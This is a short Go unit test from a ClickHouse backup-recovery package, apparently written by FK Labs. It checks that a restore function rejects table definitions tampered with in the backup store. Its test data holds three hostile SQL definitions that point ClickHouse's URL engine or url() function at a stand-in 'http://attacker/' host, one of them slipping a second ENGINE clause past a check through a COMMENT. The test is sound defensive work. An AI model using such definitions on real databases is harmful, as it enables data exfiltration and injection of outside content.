// SPDX-License-Identifier: BUSL-1.1
// Copyright (c) FK Labs LLC. Licensed under the Business Source License 1.1; see LICENSE in the repository root.

package recovery

import (
	"context"
	"strings"
	"testing"
)

// SEC-05 #1: if the definition in the backup store has been altered it is rejected without ever reaching ClickHouse (connection nil: it would panic if touched).
func TestRestoreTableDataRejectsTamperedDefinition(t *testing.T) {
	for _, def := range []string{
		"ATTACH TABLE _ UUID '4f3e9b6a-0000-4000-8000-000000000001' (`a` String) ENGINE = URL('http://attacker/', CSV)",
		"CREATE TABLE db.t UUID '4f3e9b6a-0000-4000-8000-000000000001' (`a` String) ENGINE = MergeTree ORDER BY a AS SELECT * FROM url('http://attacker/', CSV)",
		"CREATE TABLE db.t (`a` String) ENGINE = MergeTree ORDER BY a COMMENT 'ENGINE = MergeTree' ENGINE = URL('http://attacker/', CSV)",
	} {
		err := RestoreTableData(context.Background(), nil, def, "db", "t", "db", "t_tmp", "S3('x','y','z')", "")
		if err == nil || !strings.Contains(err.Error(), "kabul edilmedi") {
			t.Fatalf("reddedilmeli (%q): %v", def, err)
		}
	}
}
